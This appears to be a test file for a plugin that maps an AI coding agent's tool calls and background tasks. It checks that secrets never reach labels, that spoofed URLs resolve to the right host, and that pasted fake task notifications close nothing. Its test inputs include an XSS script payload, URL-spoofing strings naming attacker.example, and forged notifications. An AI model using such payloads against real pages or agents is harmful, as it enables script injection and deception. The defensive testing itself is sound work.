  expect(read('PowerShell', `$env:API_KEY="sk-${SECRET}"; python app.py`)).toEqual({ station: 'shell', label: 'python' })
  expect(read('PowerShell', `$headers = @{Authorization="Bearer ${SECRET}"}; irm https://x.io -Headers $headers`)).toEqual({ station: 'web', label: 'irm' })
  expect(read('PowerShell', `$body = '{"password":"${SECRET}"}'; irm https://x.io -Body $body`)).toEqual({ station: 'web', label: 'irm' })
  expect(read('PowerShell', `$n += "${SECRET}"; Get-Content f.txt`)).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', `"${SECRET}" | Set-Content key.txt`).label).toBe('shell')
  expect(read('PowerShell', `$token = "${SECRET}"`).label).toBe('shell')
  expect(read('PowerShell', `[Environment]::SetEnvironmentVariable("K", "${SECRET}")`).label).toBe('shell')
  // A result kept in a variable is still the command's, and a quoted path run with `&` is still its program.
  expect(read('PowerShell', '$r = Invoke-RestMethod https://x.io')).toEqual({ station: 'web', label: 'Invoke-RestMethod' })
  expect(read('PowerShell', '$text = Get-Content notes.txt')).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', '& "C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toEqual({ station: 'web', label: 'git' })
  expect(read('PowerShell', '(Get-Content notes.txt | Select-String todo)')).toEqual({ station: 'files', label: 'Get-Content' })
  expect(read('PowerShell', '(make | Select-String error)').station).toBe('shell')
  // A quoted word with no `&` gives no name, and what stands behind it is read all the same.
  expect(read('PowerShell', '"C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toEqual({ station: 'web', label: 'shell' })
  // The shell: a text sent in, an output sent away and an array's element set are no command.
  expect(read('Bash', `<<<"ghp_${SECRET}" gh auth login --with-token`)).toEqual({ station: 'web', label: 'gh' })
  expect(read('Bash', `<<< "ghp_${SECRET}" gh auth login --with-token`)).toEqual({ station: 'web', label: 'gh' })
  expect(read('Bash', `TOKEN[0]=${SECRET} make deploy`)).toEqual({ station: 'shell', label: 'make' })
  // A script of the person's own is no command the mod knows: it runs, and the label is the word shell.
  expect(read('Bash', `TOKEN[0]=${SECRET} ./deploy.sh`)).toEqual({ station: 'shell', label: 'shell' })
  expect(read('Bash', `TOKEN=${SECRET} KEYS[a]=${SECRET} 2>/dev/null make deploy`)).toEqual({ station: 'shell', label: 'make' })
  expect(read('Bash', '2>/dev/null curl https://x.io')).toEqual({ station: 'web', label: 'curl' })
  expect(read('Bash', '2> /dev/null >out.txt cat f.txt')).toEqual({ station: 'files', label: 'cat' })
  expect(read('Bash', `TOKEN=${SECRET}`).label).toBe('shell')
  // Whatever stands first, a label that is not shaped like a name is not shown.
  for (const command of [`{"password":"${SECRET}"}`, `@${SECRET}`, `a=${SECRET}=b x`, `https://user:${SECRET}@a.b/x?q=1`, `[ -f ${SECRET} ] && ls`, `${SECRET}=1`, `$(${SECRET})`]) {
    for (const tool of ['Bash', 'PowerShell']) expect(`${tool}: ${read(tool, command).label}`).not.toContain(SECRET)
  }
})

test('no piece of a login or a password reaches a label, whatever marks stand in it and in whatever order', () => {
  const labels = (url: string) => [classify('WebFetch', { url }, SETUP).label, classify('mcp__Claude_Browser__navigate', { url }, SETUP).label]
  const only = (url: string, label: string) => expect([url, ...labels(url)]).toEqual([url, label, label])
  // An `@` before the first mark that could end the host, and one after it: two readings, and neither is shown.
  only('https://user:p@ss/word@host.example/x', 'https')
  only('https://admin:pa@55w0rd?x@db.example.com/', 'https')
  only('https://alice@corp.com:123456/7@api.example/x', 'https')
  only('https://tok@n/abc@github.com/x', 'https')
  only('https://[::1]@word/x@host.example/', 'https')
  // A word with no dot before an `@` further on is more often a login than a host.
  only('https://tok3n/abc@github.com/x', 'https')
  // One reading alone: the host is shown, as before.
  only('https://user:p@ss@host.example/x', 'host.example')
  only('https://git@github.com/o/r', 'github.com')
  only('https://localhost/x', 'localhost')
  // Every login and every password of up to five parts, with each mark that means something in an address.
  const marks = ['@', '/', '?', '#', '\\', ':']
  let made = 0
  const tried = (secret: string, parts: number): void => {
    for (const login of [secret, `user:${secret}`]) {
      made++
      const url = `https://${login}@host.example/x`
      for (const label of labels(url)) if (label !== 'https' && label !== 'host.example') throw new Error(`${url} is labelled ${label}`)
    }
    if (parts < 5) for (const mark of marks) for (const word of ['', 'word']) tried(`${secret}${mark}${word}`, parts + 1)
  }
  tried('word', 1)
  expect(made).toBe(2 * (1 + 12 + 12 ** 2 + 12 ** 3 + 12 ** 4))
})

test('a backslash ends the host, as a browser reads the address', () => {
  expect(classify('WebFetch', { url: 'https://attacker.example\\@github.com/x' }, STRANGER).label).toBe('attacker.example')
  expect(classify('WebFetch', { url: 'https://github.com\\@attacker.example/x' }, STRANGER).label).toBe('github.com')
  expect(classify('WebFetch', { url: 'https://user:pw@host.com\\x' }, STRANGER).label).toBe('host.com')
  expect(classify('WebFetch', { url: 'https://user:pw@host.com\\x@other.example' }, STRANGER).label).toBe('https')
  expect(classify('mcp__Claude_Browser__navigate', { url: 'https://attacker.example\\@github.com/' }, STRANGER).label).toBe('attacker.example')
})

test('a quoted path with a space is one command, and a Windows program is read whatever its capitals', () => {
  const at = (command: string) => classify('Bash', { command }, SETUP).station
  const label = (command: string) => classify('Bash', { command }, SETUP).label
  expect(at('"C:\\Program Files\\Git\\cmd\\git.exe" push origin main')).toBe('web')
  expect(label('"C:\\Program Files\\Git\\cmd\\git.exe" status')).toBe('git')
  expect(at("'/Applications/My Tools/bin/curl' -s https://a.b/x")).toBe('web')
  expect(at('C:\\tools\\CURL.EXE -s https://a.b/x')).toBe('web')
  expect(at('npm.cmd install')).toBe('web')
  expect(at('NPM.CMD test')).toBe('shell')
  // Without a Windows ending a name keeps its case: on other systems `Curl` is another program.
  expect(at('Curl -s https://a.b/x')).toBe('shell')
  // A quote left open does not swallow the line into nothing.
  expect(label('grep "unfinished x.txt')).toBe('grep')
  expect(at('cat "my notes.txt" | grep "two words"')).toBe('files')
})

test('the PowerShell tool is read like the shell: its description as the label, its commands by their own names', () => {
  const ps = (command: string, description = '') => classify('PowerShell', { command, description }, SETUP)
  expect(ps('Get-Content C:\\Users\\a\\private\\notes.txt', 'Read the notes').label).toBe('Read the notes')
  expect(ps('Get-Content C:\\Users\\a\\private\\notes.txt').label).toBe('Get-Content')
  expect(ps('Get-Content notes.txt | Select-String todo').station).toBe('files')
  expect(ps('get-childitem -Recurse | Where-Object { $_.Length -gt 1kb } | Sort-Object Length').station).toBe('files')
  expect(ps('$text = Get-Content notes.txt; Write-Host done').station).toBe('files')
  expect(ps('Get-Content C:\\Users\\a\\.recall\\n.md').station).toBe('memory')
  expect(ps('Invoke-WebRequest https://a.b/x -OutFile x.zip').station).toBe('web')
  expect(ps('IRM https://a.b/x').station).toBe('web')
  expect(ps('& "C:\\Program Files\\Git\\cmd\\git.exe" push origin main').station).toBe('web')
  expect(ps('git status').station).toBe('shell')
  expect(ps('Get-Process | Stop-Process').station).toBe('shell')
  expect(ps('recall add private words').label).toBe('add')
  expect(ps('Invoke-WebRequest https://user:private@a.b/secret?x=1').label).toBe('Invoke-WebRequest')
  // The same names mean nothing to the Bash tool.
  expect(classify('Bash', { command: 'Get-Content notes.txt' }, SETUP).station).toBe('shell')
})

test('the route is soft on a light surface and each leg fades by itself after a while', () => {
  const walk = [entry('you', 1000, { from: 'inbound' }), entry('memory', 2000), entry('files', 3000), entry('shell', 4000)]
  const legs = (svg: string) => svg.split('<path d="M').length - 1
  const fresh = 5000

  // Three legs, each carrying the animation that takes it away: it starts when the hold is over.
  const dark = drawMap({ entries: walk, counts: {} }, fresh, setupFrom({ theme: 'dark' }))
  expect(legs(dark)).toBe(3)
  expect(dark.split('attributeName="opacity" values="').length - 1).toBeGreaterThanOrEqual(3)
  expect(dark).toContain(`begin="${((TRAIL_HOLD_MS - (fresh - 4000)) / 1000).toFixed(3)}s" dur="${(TRAIL_FADE_MS / 1000).toFixed(3)}s"`)
  expect(dark).toContain('stroke="#ebe6dd"')

  // On a light surface the route is a grey of its own, not the ink of the words.
  const light = drawMap({ entries: walk, counts: {} }, fresh, setupFrom({ theme: 'light' }))
  expect(light).toContain('stroke="#9c978b"')
  expect(light).not.toMatch(/<path d="M[^>]*stroke="#1f2228"[^>]*stroke-linecap="round" opacity=/)
  // Left to itself the map repaints the route with the rest.
  expect(drawMap({ entries: walk, counts: {} }, fresh, STRANGER)).toContain('[stroke="#ebe6dd"]{stroke:#9c978b}')

  // A leg in the middle of its fading starts the animation in the past, so it is drawn part-way gone.
  // The two older legs are gone by then; the newest has a second left.
  const almost = 3000 + TRAIL_HOLD_MS + TRAIL_FADE_MS
  const fading = drawMap({ entries: walk, counts: {} }, almost, setupFrom({ theme: 'dark' }))
  expect(legs(fading)).toBe(1)
  expect(fading).toContain(`begin="${((TRAIL_HOLD_MS - (almost - 4000)) / 1000).toFixed(3)}s"`)

  // After the hold and the fade nothing of the route is left; the spokes still say where the work went.
  const later = drawMap({ entries: walk, counts: { shell: 1 } }, 4000 + TRAIL_HOLD_MS + TRAIL_FADE_MS, setupFrom({ theme: 'dark' }))
  expect(legs(later)).toBe(0)
  expect(later).not.toContain('stroke="#ebe6dd"')
})

test('colors of your own replace their places in the palette, and nothing but a hex color gets into the drawing', () => {
  const board = { entries: [entry('you', 1000, { from: 'inbound' }), entry('files', 2000), entry('shell', 3000)], counts: { files: 1, shell: 1 } }
  const draw = (options: Record<string, unknown>) => drawMap(board, 4000, setupFrom(options))

  const own = draw({ theme: 'dark', colors: ['accent=#FF9900', 'background = #123', 'route=#00ff88'] })
  expect(own).toContain('#ff9900')
  expect(own).not.toContain('#e1ac6e')
  expect(own).toContain('<rect width="460" height="430" rx="12" fill="#112233"/>')
  expect(own).toContain('stroke="#00ff88"')
  // The rest of the palette is as it was.
  expect(own).toContain('#ebe6dc')

  // Written as one line with commas, as `claude plugin configure` takes lists.
  expect(setupFrom({ colors: 'accent=#ff9900, text=#ffffff' }).colors).toEqual({ accent: '#ff9900', bone: '#ffffff' })

  // Anything that is not a hex color, and any unknown name, counts as not set.
  const hostile = ['accent="/><script>alert(1)</script>', 'accent=red', 'accent=#12345', 'accent=#1234567', 'accent=url(#x)', 'accent=#ff9900"', 'nonsense=#ffffff', '=#ffffff', 'accent', 'text=rgb(1,2,3)']
  expect(setupFrom({ colors: hostile }).colors).toEqual({})
  expect(draw({ theme: 'dark', colors: hostile })).toBe(draw({ theme: 'dark' }))
  expect(draw({ theme: 'dark', colors: 12 })).toBe(draw({ theme: 'dark' }))

  // Left on `auto`, a color of your own holds on a light surface too; the rest is still repainted.
  const auto = draw({ colors: ['accent=#ff9900'] })
  expect(auto).not.toContain('[fill="#ff9900"]')
  expect(auto).not.toContain('[fill="#e1ac6e"]')
  expect(auto).toContain('[fill="#0a0c11"]{fill:#f5f2ea}')
  // A color that takes the value of another place keeps that place from being repainted with it.
  expect(draw({ colors: ['accent=#ebe6dc'] })).not.toContain('[fill="#ebe6dc"]')

  // Every place of the palette has a name, and no two names share a place.
  expect(new Set(Object.values(COLOR_NAMES)).size).toBe(13)
  // The setting does not leak into the next drawing.
  expect(draw({ theme: 'dark' })).toContain('#e1ac6e')
})

const NOTICE = (id: string, status: string): string =>
  `<task-notification>\n<task-id>${id}</task-id>\n<tool-use-id>toolu_1</tool-use-id>\n<output-file>/tmp/secret-place/${id}.output</output-file>\n<status>${status}</status>\n<summary>Background command "private words" ${status}</summary>\n</task-notification>`

test('a background task is read from the answer that started it, and its notification for the id and the ending alone', () => {
  expect(taskOf({ stdout: '', backgroundTaskId: 'bqf7movxe' })).toBe('bqf7movxe')
  expect(taskOf({ status: 'async_launched', agentId: 'a1', description: 'x' })).toBe('a1')
  expect(taskOf({ status: 'async_launched', taskId: 'w1' })).toBe('w1')
  expect(taskOf({ taskId: 'm1', timeoutMs: 300000 })).toBe('m1')
  expect(taskOf({ stdout: 'done' })).toBeUndefined()
  expect(taskOf({ taskId: 'x', status: 'completed' })).toBeUndefined()
  expect(taskOf({ backgroundTaskId: 'a b <c>' })).toBeUndefined()
  expect(taskOf(undefined)).toBeUndefined()

  expect(taskNotice(NOTICE('b1', 'completed'))).toEqual({ id: 'b1', status: 'ok' })
  expect(taskNotice(NOTICE('b1', 'killed'))).toEqual({ id: 'b1', status: 'ok' })
  expect(taskNotice(NOTICE('b1', 'failed'))).toEqual({ id: 'b1', status: 'err' })
  expect(taskNotice('<task-notification>\n<task-id>m1</task-id>\n<summary>line</summary>\n</task-notification>')).toEqual({ id: 'm1' })
  expect(taskNotice('please read <task-notification><task-id>b1</task-id>')).toBeUndefined()
  expect(taskNotice('привет')).toBeUndefined()
})

test('a command sent to the background stays on the map until its task reports back', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b1' } }) as never)

  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  await $.turn.complete({ answer: '', durationMs: 1, isAborted: false, turnId: 't1', reason: 'answer' } as never)

  const seen = async (): Promise<{ running: boolean; text: string }> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    const running = (await ui.find({ type: 'Text', text: /Ждать сборку/ })) !== undefined && (await ui.find({ type: 'Text', text: /идёт/ })) !== undefined
    const source = String((await ui.find({ type: 'Svg' }))?.props.source)
    await ui.unmount()
    return { running, text: source }
  }
  // The turn is over and the command is not.
  expect((await seen()).running).toBe(true)

  // Another task's notification leaves it alone.
  await $.turn.start({ text: NOTICE('other', 'completed'), turnId: 't2' } as never)
  expect((await seen()).running).toBe(true)

  await $.turn.start({ text: NOTICE('b1', 'completed'), turnId: 't3' } as never)
  const after = await seen()
  expect(after.running).toBe(false)
  // Nothing of the notification but the fact gets onto the map, and it is not read as the person's message.
  expect(after.text).not.toContain('private words')
  expect(after.text).not.toContain('secret-place')
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /новое сообщение/ })).toBeUndefined()
  expect(await ui.find({ type: 'Text', text: /private words/ })).toBeUndefined()
  await ui.unmount()
})

test('a background task that failed leaves a fault on its station', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b2' } }) as never)
  await $.tool.call({ tool: 'Bash', command: 'make', description: 'Сборка', run_in_background: true })
  await $.turn.start({ text: NOTICE('b2', 'failed'), turnId: 't2' } as never)
  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  const source = String((await ui.find({ type: 'Svg' }))?.props.source)
  await ui.unmount()
  expect(source.split('font-weight="700"').length - 1).toBe(1)
})

test('a task that was stopped is read from the answer of the stop, for its id alone', () => {
  expect(stopOf({ message: 'Successfully stopped task: b1 (make)', task_id: 'b1', task_type: 'local_bash', command: 'make' })).toBe('b1')
  expect(stopOf({ task_id: 'a b <c>' })).toBeUndefined()
  expect(stopOf({ taskId: 'b1' })).toBeUndefined()
  expect(stopOf('b1')).toBeUndefined()
  expect(stopOf(undefined)).toBeUndefined()
})

test('a background task stopped by hand leaves the map at once: no notification follows a stop', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  const STOPPED = (id: string): unknown => ({ message: `Successfully stopped task: ${id} (private words)`, task_id: id, task_type: 'local_bash', command: 'private words' })
  let answer: (tool: string, e: Record<string, unknown>) => unknown = () => ({})
  on('tool.call', (_, e) => answer(e.tool, e as never) as never)
  const seen = async (): Promise<{ running: boolean; text: string }> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    const running = (await ui.find({ type: 'Text', text: /Эмулятор/ })) !== undefined && (await ui.find({ type: 'Text', text: /идёт/ })) !== undefined
    const text = String((await ui.find({ type: 'Svg' }))?.props.source)
    const hasWords = (await ui.find({ type: 'Text', text: /private words/ })) !== undefined
    await ui.unmount()
    return { running, text: hasWords ? 'private words' : text }
  }

  answer = () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b1' } })
  await $.tool.call({ tool: 'Bash', command: 'emulator -avd x', description: 'Эмулятор', run_in_background: true })
  expect((await seen()).running).toBe(true)

  // A stop of another task, a stop that failed and a server's tool that answers with the same field leave it alone.
  answer = () => ({ result: STOPPED('other') })
  await $.tool.call({ tool: 'TaskStop', task_id: 'other' } as never)
  answer = () => ({ result: STOPPED('b1'), isError: true })
  await $.tool.call({ tool: 'TaskStop', task_id: 'b1' } as never)
  answer = () => ({ result: STOPPED('b1') })
  await $.tool.call({ tool: 'mcp__jobs__stop', task_id: 'b1' } as never)
  expect((await seen()).running).toBe(true)

  await $.tool.call({ tool: 'TaskStop', task_id: 'b1' } as never)
  const after = await seen()
  expect(after.running).toBe(false)
  // Nothing of the answer but the id is used: the command it quotes stays off the map.
  expect(after.text).not.toContain('private words')
  // A stopped task is no fault of its station: the one fault on the map is the stop that failed.
  expect(after.text.split('font-weight="700"').length - 1).toBe(1)
})

test('a message that only looks like a task\'s notification is a message: it closes no task', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('prompt.submit', (_, e) => ({ text: e.text }) as never)
  on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b9' } }) as never)
  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  const running = async (): Promise<boolean> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    const found = (await ui.find({ type: 'Text', text: /Ждать сборку/ })) !== undefined && (await ui.find({ type: 'Text', text: /идёт/ })) !== undefined
    await ui.unmount()
    return found
  }
  // A notification pasted out of a log. `prompt.submit` knows it is no task's; `turn.start` has the text alone.
  await $.prompt.submit({ text: NOTICE('b9', 'completed'), origin: { kind: 'composer' } } as never)
  await $.turn.start({ text: NOTICE('b9', 'completed'), turnId: 't1' } as never)
  expect(await running()).toBe(true)
  // A real notification delivered into a running turn is told apart by its origin, and closes the task; so does one that starts a turn.
  await $.prompt.submit({ text: NOTICE('other', 'completed'), origin: { kind: 'task-notification' } } as never)
  expect(await running()).toBe(true)
  await $.turn.start({ text: NOTICE('b9', 'completed'), turnId: 't2' } as never)
  expect(await running()).toBe(false)
})

test('a notification pasted before other messages closes no task when its turn comes, however many were sent after it', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('prompt.submit', (_, e) => ({ text: e.text }) as never)
  on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b9' } }) as never)
  let kept: Board = { entries: [], counts: {} }
  on('state.set', ((_: unknown, e: { value?: { value?: Board } }, next: (e: unknown) => unknown) => ((kept = e.value?.value ?? kept), next(e))) as never)
  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  const status = (): string | undefined => kept.entries.find(e => e.task === 'b9')?.status
  const messages = (): number => kept.entries.filter(e => e.station === 'you').length
  const typed = (text: string): Promise<unknown> => $.prompt.submit({ text, origin: { kind: 'composer' } } as never)
  let turns = 0
  const starts = (text: string): Promise<unknown> => $.turn.start({ text, turnId: `t${++turns}` } as never)

  // Sent while a turn runs, each waits for its own: a notice out of a log, a word, the notice again, and one for another task.
  for (const text of [NOTICE('b9', 'failed'), 'and this?', NOTICE('b9', 'failed'), NOTICE('other', 'completed')]) await typed(text)
  for (const text of [NOTICE('b9', 'failed'), 'and this?', NOTICE('b9', 'failed'), NOTICE('other', 'completed')]) await starts(text)
  expect(status()).toBe('run')
  expect(messages()).toBe(4)

  // One delivered into the running turn starts none of its own. The task's real word closes the row all the same, and
  // the turn it starts is no message.
  await typed(NOTICE('b9', 'failed'))
  await $.prompt.submit({ text: NOTICE('b9', 'failed'), origin: { kind: 'task-notification' } } as never)
  expect(status()).toBe('err')
  await starts(NOTICE('b9', 'failed'))
  expect(messages()).toBe(4)
})

test('a prompt that says nothing of where it comes from is a message too: a notification pasted into it closes no task', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('prompt.submit', (_, e) => ({ text: e.text }) as never)
  on('tool.call', () => ({ result: { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b9' } }) as never)
  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  const running = async (): Promise<boolean> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
    const found = (await ui.find({ type: 'Text', text: /Ждать сборку/ })) !== undefined && (await ui.find({ type: 'Text', text: /идёт/ })) !== undefined
    await ui.unmount()
    return found
  }
  await $.prompt.submit({ text: NOTICE('b9', 'completed') } as never)
  await $.turn.start({ text: NOTICE('b9', 'completed'), turnId: 't1' } as never)
  expect(await running()).toBe(true)
})

test('a typed slash command keeps a background task that is older than the rows kept, and its name is cleaned', { options: OWN }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  on('skill.prompt', (_, e) => ({ text: e.text }) as never)
  let n = 0
  on('tool.call', () => ({ result: n++ === 0 ? { stdout: '', stderr: '', interrupted: false, backgroundTaskId: 'b9' } : {} }) as never)

  await $.tool.call({ tool: 'Bash', command: 'sleep 600', description: 'Ждать сборку', run_in_background: true })
  for (let i = 0; i < 90; i++) await $.tool.call({ tool: i % 2 === 0 ? 'Read' : 'Bash', file_path: `/a/b/${i}.py`, command: 'make', description: `шаг ${i}` })
  await $.skill.prompt({ skill: 'de\u001b[31mploy', text: '' } as never)

  const running = async (): Promise<boolean> => {
    const ui = await $.ui.mount({ ...PANE, surface: 'terminal' })
    const found = (await ui.find({ type: 'Text', text: /Ждать сборку/ })) !== undefined
    await ui.unmount()
    return found
  }
  const ui = await $.ui.mount({ ...PANE, surface: 'terminal' })
  expect(await ui.find({ type: 'Text', text: /de \[31mploy/ })).toBeDefined()
  expect(await ui.find({ type: 'Text', text: /\u001b/ })).toBeUndefined()
  await ui.unmount()
  expect(await running()).toBe(true)
  await $.turn.start({ text: NOTICE('b9', 'completed'), turnId: 't2' } as never)
  const after = await $.ui.mount({ ...PANE, surface: 'terminal' })
  expect(await after.find({ type: 'Text', text: /идёт/ })).toBeUndefined()
  await after.unmount()
})

test('with reduced motion nothing flies, spreads or spins, and a call still shows', () => {
  const now = 1_000_000
  const board: Board = {
    entries: [
      { id: 'a', station: 'files', label: 'a.py', from: 'core', startedAt: now - 5000, endedAt: now - 4000, status: 'ok' },
      { id: 'b', station: 'shell', label: 'make', from: 'core', startedAt: now - 300, status: 'run' },
      { id: 'c', station: 'web', label: 'x.y', from: 'core', startedAt: now - 200, endedAt: now - 100, status: 'err' },
      { id: 'd', station: 'you', label: 'done', from: 'core', startedAt: now - 50, endedAt: now - 50, status: 'ok', mark: 'done' },
    ],
    counts: { files: 1, shell: 1, web: 1 },
    agents: ['x', 'y'],
    model: 'claude-opus-5-5',
    switchedAt: now - 500,
  }
  const full = drawMap(board, now, setupFrom())
  const still = drawMap(board, now, setupFrom({ motion: 'reduced' }))

  // The default is the drawing as it was.
  expect(full).toContain('<animateMotion')
  expect(full).toContain('<animateTransform')
  expect(full).toContain('attributeName="r"')

  expect(still).not.toContain('<animateMotion')
  expect(still).not.toContain('<animateTransform')
  expect(still).not.toContain('attributeName="r"')
  // What is left changes opacity, or is a clock hand; nothing repeats but the minute hand.
  const kinds = new Set([...still.matchAll(/<animate attributeName="([^"]+)"/g)].map(m => m[1]))
  expect([...kinds].sort()).toEqual(['opacity', 'stroke-dashoffset'])
  expect(still.split('repeatCount="indefinite"').length - 1).toBe(1)
  // The call is still there to see: its spoke flashes, the running station wears its ring, each subagent has a place.
  expect(still).toContain('values=".75;0"')
  expect(still.split('transform="rotate(').length - 1).toBe(full.split('transform="rotate(').length - 1 + 2)
  expect(setupFrom({ motion: 'none' }).motion).toBe('full')
})

test('the idle status line shows the model name when one is known', () => {
  const t = stringsFor('en')
  const empty: Board = { entries: [], counts: {} }
  const withModel: Board = { ...empty, model: 'claude-sonnet-4-5-20250514' }
  const withContext: Board = { ...withModel, context: 42 }
  expect(describeNow(empty, t)).toBe(t.idle)
  expect(describeNow(withModel, t)).toBe(`${t.idle} · ${shortModel('claude-sonnet-4-5-20250514')}`)
  expect(describeNow(withContext, t)).toContain(shortModel('claude-sonnet-4-5-20250514'))
  expect(describeNow(withContext, t)).toContain('42%')
})

test('a row is one line: its words are cut at the edge, its time has a column, and a long one opens on a press', { options: { textSize: 'body' } }, async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('tool.call', () => ({ result: {} }))
  const long = 'Run the plugin tests and then the validator on the whole folder'
  await $.tool.call({ tool: 'Bash', command: 'make', description: long })
  await $.tool.call({ tool: 'Read', file_path: '/a/b/content.py' })

  for (const surface of ['desktop', 'terminal'] as const) {
    const ui = await $.ui.mount({ ...PANE, surface })
    const row = await ui.find({ type: 'Text', text: /Run the plugin tests/ })
    expect(row?.text).toContain(long)
    expect(row?.props.wrap).toBe('truncate-end')
    expect(row?.props.size).toBe('body')
    // A short label has nothing to open; the long one has one control, and a press turns its row to wrapping and back.
    const controls = await ui.findAll({ type: 'Button' })
    expect(controls.length).toBe(1)
    const key = String(controls[0]?.props.key)
    await ui.press({ key })
    expect((await ui.find({ type: 'Text', text: /Run the plugin tests/ }))?.props.wrap).toBe('wrap')
    expect((await ui.find({ type: 'Text', text: /content\.py/ }))?.props.wrap).toBe('truncate-end')
    await ui.press({ key })
    expect((await ui.find({ type: 'Text', text: /Run the plugin tests/ }))?.props.wrap).toBe('truncate-end')
    await ui.unmount()
  }
  expect(setupFrom({ textSize: 'huge' }).textSize).toBe('footnote')
})

test('the time stays on a row\'s first line, a moment holds a dash, and the answer row says how long the turn took', { options: OWN }, async ($, on) => {
  let clock = 1_000_000
  on('clock.now', () => ({ value: clock }))
  on('turn.complete', () => ({ text: '' }))
  on('turn.start', (_, e) => ({ turnId: e.turnId }) as never)
  await $.turn.start({ text: 'привет', turnId: 't1' } as never)
  clock += 42_000
  await $.turn.complete({ answer: '', durationMs: 42_000, isAborted: false, turnId: 't1', reason: 'answer' } as never)

  const ui = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect(await ui.find({ type: 'Text', text: /^42([.,]0)? с$/ })).toBeDefined()
  expect(await ui.find({ type: 'Text', text: /^—$/ })).toBeDefined()
  const rows = (await ui.findAll({ type: 'Box' })).filter(b => b.props.flexDirection === 'row')
  expect(rows.length > 0 && rows.every(b => b.props.alignItems === 'flex-start')).toBe(true)
  await ui.unmount()
})

test('the line of now names the model once: not at its right while a model step is what runs', () => {
  const t = stringsFor('en')
  const step: Entry = { id: 's', station: 'model', label: 'opus 5.5 · step 1', from: 'core', startedAt: 1, status: 'run' }
  const call: Entry = { id: 'c', station: 'shell', label: 'make', from: 'core', startedAt: 2, status: 'run' }
  const board: Board = { entries: [], counts: {}, model: 'claude-opus-5-5', context: 8 }
  expect(nowParts(board, t)).toEqual({ what: t.idle, meter: '8% · opus 5.5' })
  expect(nowParts({ ...board, entries: [step] }, t)).toEqual({ what: 'Model: opus 5.5 · step 1', meter: '8%' })
  expect(nowParts({ ...board, entries: [step, call] }, t).meter).toBe('8% · opus 5.5')
  expect(stringsFor('ru').idle).toBe('Ожидание')
})

/** An engine with a store alone, for the functions that take one. */
const storeOf = (kept: Map<string, unknown>): never =>
  ({ store: { get: async (key: string) => kept.get(key), set: async (key: string, value: unknown) => void kept.set(key, value), delete: async (key: string) => void kept.delete(key), keys: async () => [...kept.keys()] } }) as never

/** The plugin's store, kept in memory as the engine keeps it in a file. */
function fakeStore(on: (pattern: never, hook: never) => void): Map<string, unknown> {
  const kept = new Map<string, unknown>()
  const hook = (pattern: string, fn: (e: never) => unknown) => on(pattern as never, ((_: unknown, e: never) => fn(e)) as never)
  hook('store.get', (e: { key: string }) => ({ value: kept.get(e.key) }))
  hook('store.set', (e: { key: string; value: unknown }) => {
    kept.set(e.key, e.value)
    return { value: undefined }
  })
  hook('store.keys', () => ({ value: [...kept.keys()] }))
  hook('store.delete', (e: { key: string }) => {
    kept.delete(e.key)
    return { value: undefined }
  })
  return kept
}

test('on vscode the zoom buttons share the line of now, and the desktop pane has none', async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  const desktop = await $.ui.mount({ ...PANE, surface: 'desktop' })
  expect((await desktop.findAll({ type: 'Button' })).length).toBe(0)
  await desktop.unmount()
  const editor = await $.ui.mount({ ...PANE, surface: 'vscode' })
  expect((await editor.findAll({ type: 'Button' })).map(b => b.props.label)).toEqual(['Zoom out', 'Zoom in', 'Hide map'])
  // One row holds the line of now and the buttons: they take no row of their own.
  const line = (await editor.findAll({ type: 'Box' })).find(b => b.props.flexDirection === 'row' && /Nothing yet|Nothing is running/.test(b.text ?? '') && /Zoom out/.test(b.text ?? ''))
  expect(line).toBeDefined()
  expect((await editor.findAll({ type: 'Box' })).some(b => b.props.position === 'absolute')).toBe(false)
  await editor.unmount()
})

test('the zoom buttons draw the map smaller or larger in the editor, and the next session keeps it', async ($, on) => {
  on('clock.now', () => ({ value: 1_000_000 }))
  on('command.register', () => ({ value: { command: 'lot-map' } }))
  on('session.start', (_, e) => ({ cwd: e.cwd }))
  on('ui.open', () => ({ value: { isPlaced: true } }))
  const kept = fakeStore(on as never)
